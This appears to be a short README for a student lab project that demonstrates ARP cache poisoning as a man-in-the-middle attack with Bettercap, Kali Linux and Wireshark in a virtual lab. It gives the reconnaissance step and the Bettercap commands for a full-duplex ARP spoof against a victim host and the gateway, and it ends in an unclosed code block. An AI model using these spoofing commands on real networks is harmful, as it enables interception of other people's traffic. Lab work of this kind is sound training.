# MITM Attack Analysis: ARP Spoofing & Traffic Interception

## 📌 Project Overview
This laboratory project demonstrates the mechanics of a **Man-in-the-Middle (MITM)** attack via **ARP Cache Poisoning**. The goal was to intercept and analyze traffic between a victim host and the network gateway by placing an attacker machine (Kali Linux) symmetrically in the communication path.

## 🛠️ Tools Used
*   **Kali Linux:** Attacker OS
*   **Bettercap v2.41.5:** For network probing and active ARP spoofing.
*   **Wireshark:** For packet inspection and verification of ARP poisoning.
*   **VirtualBox/VMware:** For a safe, isolated lab environment.

## 🚀 Lab Workflow

### 1. Reconnaissance
Identified the local network structure and mapped the gateway:
- **Gateway:** `192.168.1.1`
- **Attacker (Host C):** `192.168.1.12`

Used `net.probe on` in Bettercap to discover active endpoints and ZeroConf services (mDNS), identifying target devices such as iPads and workstations.

### 2. Execution
Performed a **Full-Duplex** ARP spoof to intercept bidirectional traffic:
```bash
set arp.spoof.targets 192.168.1.8, 192.168.1.1
set arp.spoof.fullduplex true
arp.spoof on

#Author
Nweke Chigozie
